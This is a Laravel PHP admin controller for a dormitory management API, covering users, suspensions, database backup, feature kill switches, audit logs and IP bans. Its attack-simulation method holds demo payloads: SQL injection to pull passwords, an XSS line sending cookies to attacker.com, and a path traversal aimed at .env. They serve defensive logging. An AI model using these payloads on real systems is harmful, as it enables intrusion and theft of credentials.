<?php

namespace App\Http\Controllers\Api;

use App\Http\Controllers\Controller;
use App\Models\Announcement;
use App\Models\Bed;
use App\Models\Bill;
use App\Models\Building;
use App\Models\Conversation;
use App\Models\Dorm;
use App\Models\Floor;
use App\Models\MaintenanceRequest;
use App\Models\Meeting;
use App\Models\Message;
use App\Models\AuditLog;
use App\Models\BannedIp;
use App\Services\AuditLogger;
use App\Services\DatabaseBackup;
use App\Services\SecurityManager;
use App\Models\Payment;
use App\Models\Room;
use App\Models\Student;
use App\Models\User;
use Illuminate\Http\JsonResponse;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Artisan;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Hash;
use Illuminate\Validation\Rule;

class SuperAdminController extends Controller
{
    /**
     * List all system users with role stats, search, and pagination.
     */
    public function users(Request $request): JsonResponse
    {
        $query = User::query()->with(['student.bed.room.floor.building.dorm']);

        // Check and lift expired suspensions on demand
        User::where('is_suspended', true)
            ->whereNotNull('suspended_until')
            ->where('suspended_until', '<=', now())
            ->update([
                'is_suspended' => false,
                'suspended_until' => null,
                'suspended_reason' => null,
                'suspended_at' => null,
                'suspended_by' => null,
            ]);

        if ($search = $request->input('search')) {
            $query->where(function ($q) use ($search) {
                $q->where('name', 'like', "%{$search}%")
                    ->orWhere('email', 'like', "%{$search}%")
                    ->orWhere('phone', 'like', "%{$search}%");
            });
        }

        if ($role = $request->input('role')) {
            $query->where('role', $role);
        }

        if ($request->has('suspended') && $request->input('suspended') !== '') {
            $isSuspended = filter_var($request->input('suspended'), FILTER_VALIDATE_BOOLEAN);
            $query->where('is_suspended', $isSuspended);
        }

        $sortField = $request->input('sort_by', 'created_at');
        $sortOrder = $request->input('sort_order', 'desc');
        if (in_array($sortField, ['id', 'name', 'email', 'role', 'is_suspended', 'suspended_until', 'created_at'], true)) {
            $query->orderBy($sortField, $sortOrder === 'asc' ? 'asc' : 'desc');
        }

        $users = $query->paginate($request->integer('per_page', 25));

        $counts = [
            'total' => User::count(),
            'super_admin' => User::where('role', 'super_admin')->count(),
            'admin' => User::where('role', 'admin')->count(),
            'leader' => User::where('role', 'leader')->count(),
            'student' => User::where('role', 'student')->count(),
            'suspended' => User::where('is_suspended', true)->count(),
        ];

        return response()->json([
            'users' => $users,
            'counts' => $counts,
        ]);
    }

    /**
     * Create any user account with any role.
     */
    public function createUser(Request $request): JsonResponse
    {
        $validated = $request->validate([
            'name' => 'required|string|max:255',
            'email' => 'required|email|max:255|unique:users,email',
            'password' => 'required|string|min:6',
            'role' => ['required', Rule::in(['super_admin', 'admin', 'leader', 'student'])],
            'phone' => 'nullable|string|max:50',
            'profile_photo_url' => 'nullable|string|max:500',
        ]);

        $user = User::create([
            'name' => $validated['name'],
            'email' => $validated['email'],
            'password' => $validated['password'],
            'role' => $validated['role'],
            'phone' => $validated['phone'] ?? null,
            'profile_photo_url' => $validated['profile_photo_url'] ?? null,
        ]);

        return response()->json([
            'message' => "User {$user->email} created successfully as {$user->role}.",
            'user' => $user,
        ], 201);
    }

    /**
     * Update user details including role.
     */
    public function updateUser(Request $request, User $user): JsonResponse
    {
        $validated = $request->validate([
            'name' => 'sometimes|required|string|max:255',
            'email' => ['sometimes', 'required', 'email', 'max:255', Rule::unique('users')->ignore($user->id)],
            'phone' => 'nullable|string|max:50',
            'role' => ['sometimes', 'required', Rule::in(['super_admin', 'admin', 'leader', 'student'])],
        ]);

        // Safety check: Don't let last super admin demote themselves
        if (isset($validated['role']) && $validated['role'] !== 'super_admin' && $user->role === 'super_admin') {
            $otherSuperAdmins = User::where('role', 'super_admin')->where('id', '!=', $user->id)->count();
            if ($otherSuperAdmins === 0) {
                return response()->json([
                    'message' => 'Cannot demote the only Super Admin. Please create or promote another Super Admin first.',
                ], 422);
            }
        }

        $user->update($validated);

        return response()->json([
            'message' => "User {$user->email} updated successfully.",
            'user' => $user->fresh(),
        ]);
    }

    /**
     * Direct role switch for quick promotions/demotions.
     */
    public function updateRole(Request $request, User $user): JsonResponse
    {
        $validated = $request->validate([
            'role' => ['required', Rule::in(['super_admin', 'admin', 'leader', 'student'])],
        ]);

        if ($validated['role'] !== 'super_admin' && $user->role === 'super_admin') {
            $otherSuperAdmins = User::where('role', 'super_admin')->where('id', '!=', $user->id)->count();
            if ($otherSuperAdmins === 0) {
                return response()->json([
                    'message' => 'Cannot demote the only Super Admin in the system.',
                ], 422);
            }
        }

        $oldRole = $user->role;
        $user->role = $validated['role'];
        $user->save();

        return response()->json([
            'message' => "User {$user->email} role changed from {$oldRole} to {$user->role}.",
            'user' => $user,
        ]);
    }

    /**
     * Reset any user's password directly (Developer power).
     */
    public function resetPassword(Request $request, User $user): JsonResponse
    {
        $validated = $request->validate([
            'password' => 'required|string|min:6',
        ]);

        $user->password = $validated['password'];
        $user->save();

        return response()->json([
            'message' => "Password for {$user->email} has been successfully reset.",
        ]);
    }

    /**
     * Delete user with safety guard against self-deletion.
     */
    public function deleteUser(Request $request, User $user): JsonResponse
    {
        if ($user->id === $request->user()->id) {
            return response()->json([
                'message' => 'You cannot delete your own account.',
            ], 422);
        }

        if ($user->role === 'super_admin') {
            $otherSuperAdmins = User::where('role', 'super_admin')->where('id', '!=', $user->id)->count();
            if ($otherSuperAdmins === 0) {
                return response()->json([
                    'message' => 'Cannot delete the only Super Admin account.',
                ], 422);
            }
        }

        $email = $user->email;
        $user->delete();

        return response()->json([
            'message' => "User {$email} has been deleted.",
        ]);
    }

    /**
     * Developer System Diagnostics & Entity Breakdown.
     */
    public function systemInfo(): JsonResponse
    {
        $dbDriver = config('database.default');
        $dbName = config("database.connections.{$dbDriver}.database");
        $dbHost = config("database.connections.{$dbDriver}.host");

        $stats = [
            'users' => User::count(),
            'dorms' => Dorm::count(),
            'buildings' => Building::count(),
            'floors' => Floor::count(),
            'rooms' => Room::count(),
            'beds' => Bed::count(),
            'students' => Student::count(),
            'bills' => Bill::count(),
            'payments' => Payment::count(),
            'maintenance_requests' => MaintenanceRequest::count(),
            'announcements' => Announcement::count(),
            'meetings' => Meeting::count(),
            'conversations' => Conversation::count(),
            'messages' => Message::count(),
        ];

        $system = [
            'php_version' => PHP_VERSION,
            'laravel_version' => app()->version(),
            'environment' => app()->environment(),
            'debug_mode' => (bool) config('app.debug'),
            'database_driver' => $dbDriver,
            'database_name' => $dbName,
            'database_host' => $dbHost,
            'server_time' => now()->toIso8601String(),
            'timezone' => config('app.timezone'),
        ];

        return response()->json([
            'system' => $system,
            'stats' => $stats,
        ]);
    }

    /**
     * Every table and every row, as one downloadable .sql file.
     *
     * The button in the console header calls this: one click, one file, no
     * options to get wrong. The dump is taken first and the audit entry written
     * afterwards, so the counts reported are the ones in the file rather than
     * the ones after the entry that records it.
     */
    public function backupDatabase(Request $request)
    {
        $backup = DatabaseBackup::dump();

        AuditLogger::record(
            $request->user(),
            'database_backup',
            'Downloaded a full database backup: '.$backup['tables'].' tables, '.$backup['rows'].' rows.',
            'system',
            'warning',
            'success',
            200,
            $request,
            [
                'tables' => $backup['tables'],
                'rows' => $backup['rows'],
                'bytes' => strlen($backup['sql']),
            ],
        );

        return response($backup['sql'], 200, [
            'Content-Type' => 'application/sql; charset=UTF-8',
            'Content-Disposition' => 'attachment; filename="'.DatabaseBackup::filename().'"',
            'Cache-Control' => 'no-store, no-cache, must-revalidate, private',
        ]);
    }

    /**
     * Clear system caches (Developer power).
     */
    public function clearCache(Request $request): JsonResponse
    {
        $type = $request->input('type', 'all');
        $results = [];

        try {
            if ($type === 'all' || $type === 'cache') {
                Artisan::call('cache:clear');
                $results['cache'] = trim(Artisan::output());
            }

            if ($type === 'all' || $type === 'config') {
                Artisan::call('config:clear');
                $results['config'] = trim(Artisan::output());
            }

            if ($type === 'all' || $type === 'route') {
                Artisan::call('route:clear');
                $results['route'] = trim(Artisan::output());
            }

            if ($type === 'all' || $type === 'view') {
                Artisan::call('view:clear');
                $results['view'] = trim(Artisan::output());
            }

            return response()->json([
                'message' => 'Cache cleared successfully.',
                'type' => $type,
                'outputs' => $results,
            ]);
        } catch (\Throwable $e) {
            return response()->json([
                'message' => 'Failed to clear cache: ' . $e->getMessage(),
            ], 500);
        }
    }

    /**
     * Temporarily suspend a user account.
     */
    public function suspendUser(Request $request, User $user): JsonResponse
    {
        if ($user->id === $request->user()->id) {
            return response()->json([
                'message' => 'You cannot suspend your own account.',
            ], 422);
        }

        if ($user->role === 'super_admin') {
            return response()->json([
                'message' => 'Super Admin accounts cannot be suspended.',
            ], 422);
        }

        $validated = $request->validate([
            'reason' => 'required|string|max:1000',
            'until' => 'required|date|after:now',
        ]);

        $suspendedUntil = \Carbon\Carbon::parse($validated['until']);

        $user->update([
            'is_suspended' => true,
            'suspended_reason' => $validated['reason'],
            'suspended_until' => $suspendedUntil,
            'suspended_at' => now(),
            'suspended_by' => $request->user()->id,
        ]);

        // Revoke active sessions / API tokens immediately
        $user->tokens()->delete();

        // Send in-app notification to the user
        \App\Models\Notification::create([
            'user_id' => $user->id,
            'title' => 'Account Temporarily Suspended',
            'message' => "Your account has been temporarily suspended until {$suspendedUntil->format('d/m/Y H:i')}. Reason: {$user->suspended_reason}",
            'type' => 'general',
        ]);

        return response()->json([
            'message' => "User {$user->email} has been suspended until {$suspendedUntil->format('Y-m-d H:i')}.",
            'user' => $user->fresh(['student.bed.room.floor.building.dorm']),
        ]);
    }

    /**
     * Lift suspension and reactivate user account immediately.
     */
    public function unsuspendUser(Request $request, User $user): JsonResponse
    {
        $user->update([
            'is_suspended' => false,
            'suspended_reason' => null,
            'suspended_until' => null,
            'suspended_at' => null,
            'suspended_by' => null,
        ]);

        \App\Models\Notification::create([
            'user_id' => $user->id,
            'title' => 'Account Reopened',
            'message' => 'Your account suspension has been lifted. You can now use the platform normally.',
            'type' => 'general',
        ]);

        return response()->json([
            'message' => "Suspension lifted for {$user->email}. Account is now active.",
            'user' => $user->fresh(['student.bed.room.floor.building.dorm']),
        ]);
    }

    /**
     * Get all system features, kill switches, and custom route rules.
     */
    public function features(): JsonResponse
    {
        $config = \App\Services\FeatureManager::getConfig();
        $features = $config['features'];
        $customRules = $config['custom_rules'];

        $total = count($features) + count($customRules);
        $disabledCount = 0;
        foreach ($features as $f) {
            if (!$f['enabled']) {
                $disabledCount++;
            }
        }
        foreach ($customRules as $r) {
            if ($r['enabled'] ?? true) {
                $disabledCount++;
            }
        }

        return response()->json([
            'features' => $features,
            'custom_rules' => $customRules,
            'counts' => [
                'total' => $total,
                'enabled' => $total - $disabledCount,
                'disabled' => $disabledCount,
            ],
        ]);
    }

    /**
     * Toggle a system feature / module on or off.
     */
    public function toggleFeature(Request $request, string $key): JsonResponse
    {
        $enabled = $request->has('enabled') ? (bool) $request->input('enabled') : null;
        $message = $request->input('disabled_message');

        try {
            $updated = \App\Services\FeatureManager::toggleFeature($key, $enabled, $message);
            $statusStr = $updated['enabled'] ? 'enabled' : 'disabled';

            return response()->json([
                'message' => "Feature \"{$updated['name']}\" has been {$statusStr}.",
                'feature' => $updated,
            ]);
        } catch (\InvalidArgumentException $e) {
            return response()->json(['message' => $e->getMessage()], 404);
        }
    }

    /**
     * Update feature details (e.g. disabled message).
     */
    public function updateFeature(Request $request, string $key): JsonResponse
    {
        $config = \App\Services\FeatureManager::getConfig();
        $found = false;
        $updated = null;

        foreach ($config['features'] as &$f) {
            if ($f['key'] === $key) {
                if ($request->has('enabled')) {
                    $f['enabled'] = (bool) $request->input('enabled');
                    $f['disabled_at'] = $f['enabled'] ? null : now()->toIso8601String();
                }
                if ($request->filled('disabled_message')) {
                    $f['disabled_message'] = trim($request->input('disabled_message'));
                }
                $found = true;
                $updated = $f;
                break;
            }
        }

        if (!$found) {
            return response()->json(['message' => "Feature {$key} not found."], 404);
        }

        \App\Services\FeatureManager::saveConfig($config);

        return response()->json([
            'message' => "Feature updated successfully.",
            'feature' => $updated,
        ]);
    }

    /**
     * Add a custom route kill switch rule.
     */
    public function addCustomRule(Request $request): JsonResponse
    {
        $validated = $request->validate([
            'name' => 'required|string|max:255',
            'pattern' => 'required|string|max:255',
            'methods' => 'nullable|array',
            'disabled_message' => 'nullable|string|max:500',
        ]);

        $rule = \App\Services\FeatureManager::addCustomRule($validated);

        return response()->json([
            'message' => "Custom kill-switch rule created for {$rule['pattern']}.",
            'rule' => $rule,
        ], 201);
    }

    /**
     * Toggle a custom route kill switch.
     */
    public function toggleCustomRule(Request $request, string $id): JsonResponse
    {
        $enabled = $request->has('enabled') ? (bool) $request->input('enabled') : null;
        try {
            $updated = \App\Services\FeatureManager::toggleCustomRule($id, $enabled);
            $status = ($updated['enabled'] ?? true) ? 'activated (blocked)' : 'deactivated (allowed)';

            return response()->json([
                'message' => "Custom rule {$updated['name']} is now {$status}.",
                'rule' => $updated,
            ]);
        } catch (\InvalidArgumentException $e) {
            return response()->json(['message' => $e->getMessage()], 404);
        }
    }

    /**
     * Delete a custom route kill switch rule.
     */
    public function deleteCustomRule(Request $request, string $id): JsonResponse
    {
        \App\Services\FeatureManager::deleteCustomRule($id);

        return response()->json([
            'message' => 'Custom route rule deleted successfully.',
        ]);
    }

    /**
     * Public / general feature availability status for UI consumers.
     */
    public function publicFeatureStatus(): JsonResponse
    {
        $config = \App\Services\FeatureManager::getConfig();
        $disabled = [];
        foreach ($config['features'] as $f) {
            if (!$f['enabled']) {
                $disabled[$f['key']] = [
                    'name' => $f['name'],
                    'message' => $f['disabled_message'],
                    'disabled_at' => $f['disabled_at'] ?? null,
                ];
            }
        }

        return response()->json([
            'disabled_features' => $disabled,
        ]);
    }

    /**
     * List system audit logs with multi-role filtering, attack filters, and search.
     */
    public function auditLogs(Request $request): JsonResponse
    {
        $query = AuditLog::query()->with('user');

        // Search keyword
        if ($search = trim($request->input('search', ''))) {
            $query->where(function ($q) use ($search) {
                $q->where('description', 'like', "%{$search}%")
                    ->orWhere('user_name', 'like', "%{$search}%")
                    ->orWhere('user_email', 'like', "%{$search}%")
                    ->orWhere('ip_address', 'like', "%{$search}%")
                    ->orWhere('action', 'like', "%{$search}%")
                    ->orWhere('attack_type', 'like', "%{$search}%")
                    ->orWhere('attack_payload', 'like', "%{$search}%");
            });
        }

        // Role filter (student, leader, admin, super_admin, guest)
        if ($role = $request->input('role')) {
            if ($role !== 'all') {
                $query->where('role', $role);
            }
        }

        // Category filter (security, auth, billing, operations, system, facility, communication)
        if ($category = $request->input('category')) {
            if ($category !== 'all') {
                $query->where('category', $category);
            }
        }

        // Severity filter (info, warning, high, critical)
        if ($severity = $request->input('severity')) {
            if ($severity !== 'all') {
                $query->where('severity', $severity);
            }
        }

        // Attack or General stream toggle
        if ($type = $request->input('type')) {
            if ($type === 'attacks') {
                $query->where('is_attack', true);
            } elseif ($type === 'general') {
                $query->where('is_attack', false);
            }
        }

        // Specific attack type filter
        if ($attackType = $request->input('attack_type')) {
            if ($attackType !== 'all') {
                $query->where('attack_type', $attackType);
            }
        }

        // Status filter (blocked, success, failed, warning)
        if ($status = $request->input('status')) {
            if ($status !== 'all') {
                $query->where('status', $status);
            }
        }

        $logs = $query->orderBy('created_at', 'desc')
            ->paginate($request->integer('per_page', 25));

        return response()->json([
            'logs' => $logs,
        ]);
    }

    /**
     * Aggregated audit & threat statistics for dashboard overview.
     */
    public function auditLogStats(): JsonResponse
    {
        $totalEvents = AuditLog::count();
        $totalAttacks = AuditLog::where('is_attack', true)->count();
        $blockedAttacks = AuditLog::where('is_attack', true)->where('status', 'blocked')->count();

        // Breakdown by role
        $roles = [
            'student' => AuditLog::where('role', 'student')->count(),
            'leader' => AuditLog::where('role', 'leader')->count(),
            'admin' => AuditLog::where('role', 'admin')->count(),
            'super_admin' => AuditLog::where('role', 'super_admin')->count(),
            'guest' => AuditLog::where('role', 'guest')->count(),
        ];

        // Breakdown by attack type
        $attackTypes = AuditLog::where('is_attack', true)
            ->whereNotNull('attack_type')
            ->selectRaw('attack_type, count(*) as count')
            ->groupBy('attack_type')
            ->pluck('count', 'attack_type');

        // Breakdown by severity
        $severities = [
            'critical' => AuditLog::where('severity', 'critical')->count(),
            'high' => AuditLog::where('severity', 'high')->count(),
            'warning' => AuditLog::where('severity', 'warning')->count(),
            'info' => AuditLog::where('severity', 'info')->count(),
        ];

        // Recent high-risk attacks
        $recentThreats = AuditLog::where('is_attack', true)
            ->orderBy('created_at', 'desc')
            ->take(5)
            ->get();

        return response()->json([
            'stats' => [
                'total_events' => $totalEvents,
                'total_attacks' => $totalAttacks,
                'blocked_attacks' => $blockedAttacks,
                'defense_rate' => $totalAttacks > 0 ? round(($blockedAttacks / $totalAttacks) * 100, 1) : 100,
                'roles' => $roles,
                'attack_types' => $attackTypes,
                'severities' => $severities,
                'recent_threats' => $recentThreats,
            ],
        ]);
    }

    /**
     * Safely simulate a cyber attack to demonstrate detection and explain the technique.
     */
    public function simulateAttack(Request $request): JsonResponse
    {
        $type = $request->input('type', 'SQL_INJECTION');

        $scenarios = [
            'SQL_INJECTION' => [
                'attack_type' => 'SQL_INJECTION',
                'severity' => 'critical',
                'attack_vector' => "Simulated Query Parameter 'student_id'",
                'attack_payload' => "105' OR '1'='1' UNION SELECT 1,email,password,4,5,6 FROM users--",
                'action' => 'simulated_sqli_attempt',
                'explanation' => "ការវាយប្រហារ SQL Injection (SQLi) [Simulated Test]៖ ជនវាយប្រហារបានព្យាយាមបញ្ចូល SQL syntax 'UNION SELECT' ទៅក្នុង Parameter student_id ដើម្បីបំបែក query structure និងទាញយក Hashed Passwords ពីតារាង users។",
                'mitigation' => "ប្រព័ន្ធ Security Shield បានចាប់ និង Block សំណើនេះភ្លាមៗ (403 Forbidden)។ Eloquent ORM ប្រើប្រាស់ PDO Prepared Statements មិនអនុញ្ញាតឱ្យ execute input ឡើយ។",
            ],
            'XSS' => [
                'attack_type' => 'XSS',
                'severity' => 'high',
                'attack_vector' => "Simulated Body 'announcement_title'",
                'attack_payload' => "<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script>",
                'action' => 'simulated_xss_attempt',
                'explanation' => "ការវាយប្រហារ Cross-Site Scripting (XSS) [Simulated Test]៖ ជនវាយប្រហារព្យាយាមបញ្ចូល JavaScript Code ទៅក្នុងចំណងជើងសេចក្តីជូនដំណឹង ដើម្បីលួច Authentication Tokens របស់សិស្ស និង Admin ដែលបើកមើលទំព័រ។",
                'mitigation' => "Security Shield បានច្រោះកូដ Script ចេញភ្លាមៗ ហើយ Vue 3 Template Engine អនុវត្ត HTML Auto-Escaping។",
            ],
            'PATH_TRAVERSAL' => [
                'attack_type' => 'PATH_TRAVERSAL',
                'severity' => 'critical',
                'attack_vector' => "Simulated Query 'filepath'",
                'attack_payload' => "../../../../var/www/dormpay/.env",
                'attack_explanation' => "ការវាយប្រហារ Path Traversal [Simulated Test]៖ ជនវាយប្រហារប្រើ Dot-Dot-Slash sequences ដើម្បីដើរចេញពី public folder ក្នុងបំណងលួចអាន File .env ដែលផ្ទុក Database Passwords និង Encryption Keys។",
                'mitigation' => "Blocked ដោយ Path Pattern Matching។ ឯកសារទាំងអស់ត្រូវបាន isolate ក្នុង Protected Storage Disks។",
            ],
            'BRUTE_FORCE' => [
                'attack_type' => 'BRUTE_FORCE',
                'severity' => 'high',
                'attack_vector' => "Simulated Route POST /api/login",
                'attack_payload' => "10 rapid failed login attempts under 30 seconds",
                'action' => 'simulated_brute_force',
                'explanation' => "ការវាយប្រហារ Brute Force / Password Guessing [Simulated Test]៖ កម្មវិធី Bot ព្យាយាមទាយ Password ដោយសាកល្បង Login ញឹកញាប់ក្នុងរយៈពេលខ្លី។",
                'mitigation' => "Triggered Rate Limiting (Throttle) និង Temporary IP Lockout (HTTP 429)។",
            ],
            'MALICIOUS_SCANNER' => [
                'attack_type' => 'MALICIOUS_SCANNER',
                'severity' => 'high',
                'attack_vector' => "Simulated User-Agent Header",
                'attack_payload' => "sqlmap/1.8#stable (automated vulnerability scanner)",
                'action' => 'simulated_scanner_probe',
                'explanation' => "ការស្កេនដោយ Scanner ស្វ័យប្រវត្តិ [Simulated Test]៖ ឧបករណ៍ Hacker Tool (sqlmap) កំពុងស្វែងរកចន្លោះប្រហោងលើ API endpoints ដោយស្វ័យប្រវត្តិ។",
                'mitigation' => "Blocked ភ្លាមៗដោយ Bot Signature Filter។",
            ],
        ];

        $scenario = $scenarios[$type] ?? $scenarios['SQL_INJECTION'];

        $simulatedLog = AuditLog::create([
            'user_id' => $request->user()?->id,
            'user_name' => 'Super Admin (Simulation Test)',
            'user_email' => $request->user()?->email,
            'role' => 'super_admin',
            'action' => 'simulated_' . strtolower($scenario['attack_type']) . '_test',
            'category' => 'security',
            'severity' => $scenario['severity'],
            'description' => "Security Simulation: Tested {$scenario['attack_type']} detection engine",
            'ip_address' => $request->ip(),
            'user_agent' => $request->header('User-Agent'),
            'method' => 'POST',
            'url' => $request->fullUrl(),
            'status' => 'blocked',
            'status_code' => 403,
            'is_attack' => true,
            'attack_type' => $scenario['attack_type'],
            'attack_vector' => $scenario['attack_vector'],
            'attack_payload' => $scenario['attack_payload'],
            'attack_explanation' => $scenario['explanation'] ?? $scenario['attack_explanation'],
            'mitigation' => $scenario['mitigation'],
            'metadata' => ['simulated' => true, 'triggered_by' => $request->user()?->name],
        ]);

        return response()->json([
            'message' => "Simulated {$scenario['attack_type']} attack executed and captured successfully.",
            'log' => $simulatedLog,
        ]);
    }

    /**
     * Clear audit logs with retention controls.
     */
    public function clearAuditLogs(Request $request): JsonResponse
    {
        $keepAttacks = $request->boolean('keep_attacks', true);
        $olderThanDays = $request->integer('older_than_days', 0);

        $query = AuditLog::query();

        if ($keepAttacks) {
            $query->where('is_attack', false);
        }

        if ($olderThanDays > 0) {
            $query->where('created_at', '<', now()->subDays($olderThanDays));
        }

        $deletedCount = $query->delete();

        return response()->json([
            'message' => "Successfully cleared {$deletedCount} audit log records.",
            'deleted' => $deletedCount,
        ]);
    }

    /**
     * Retrieve current active defense firewall configuration and banned IP list.
     */
    public function getSecurityDefense(Request $request): JsonResponse
    {
        $config = SecurityManager::getConfig();
        $bannedIps = BannedIp::orderBy('created_at', 'desc')->get();

        $stats = [
            'total_active_bans' => BannedIp::where('is_active', true)->count(),
            'total_attacks_detected' => AuditLog::where('is_attack', true)->count(),
            'attacks_24h' => AuditLog::where('is_attack', true)->where('created_at', '>=', now()->subHours(24))->count(),
            'emergency_lockdown' => (bool) ($config['emergency_lockdown'] ?? false),
        ];

        return response()->json([
            'config' => $config,
            'banned_ips' => $bannedIps,
            'stats' => $stats,
        ]);
    }

    /**
     * Update active security defense configuration.
     */
    public function updateSecurityDefense(Request $request): JsonResponse
    {
        $validated = $request->validate([
            'shield_enabled' => 'nullable|boolean',
            'auto_ban_enabled' => 'nullable|boolean',
            'auto_ban_threshold' => 'nullable|integer|min:1|max:10',
            'auto_ban_hours' => 'nullable|integer|min:0|max:8760',
            'rate_limit_enabled' => 'nullable|boolean',
            'rate_limit_rpm' => 'nullable|integer|min:10|max:2000',
            'security_headers_enabled' => 'nullable|boolean',
            'input_sanitization_enabled' => 'nullable|boolean',
            'emergency_lockdown' => 'nullable|boolean',
        ]);

        $saved = SecurityManager::saveConfig($validated);

        AuditLogger::record(
            $request->user(),
            'updated_security_firewall_config',
            'Super admin updated active defense firewall configuration',
            'security',
            !empty($saved['emergency_lockdown']) ? 'critical' : 'info',
            'success',
            200,
            $request
        );

        return response()->json([
            'message' => 'Active security defense configuration updated successfully.',
            'config' => $saved,
        ]);
    }

    /**
     * Manually jail/ban an IP address.
     */
    public function banIp(Request $request): JsonResponse
    {
        $validated = $request->validate([
            'ip_address' => 'required|ip',
            'reason' => 'required|string|max:255',
            'hours' => 'nullable|integer|min:0|max:8760',
        ]);

        $banned = SecurityManager::banIp(
            $validated['ip_address'],
            $validated['reason'],
            $validated['hours'] ?? 24,
            $request->user()?->name ?? 'Super Admin'
        );

        AuditLogger::record(
            $request->user(),
            'manually_banned_ip',
            "Super admin manually jailed IP {$validated['ip_address']} - Reason: {$validated['reason']}",
            'security',
            'warning',
            'success',
            200,
            $request
        );

        return response()->json([
            'message' => "IP {$validated['ip_address']} has been successfully banned.",
            'banned_ip' => $banned,
        ]);
    }

    /**
     * Unban a jailed IP address.
     */
    public function unbanIp(Request $request, string $ip): JsonResponse
    {
        SecurityManager::unbanIp($ip);

        AuditLogger::record(
            $request->user(),
            'unbanned_ip',
            "Super admin unbanned and pardoned IP {$ip}",
            'security',
            'info',
            'success',
            200,
            $request
        );

        return response()->json([
            'message' => "IP {$ip} has been pardoned and unbanned successfully.",
        ]);
    }
}

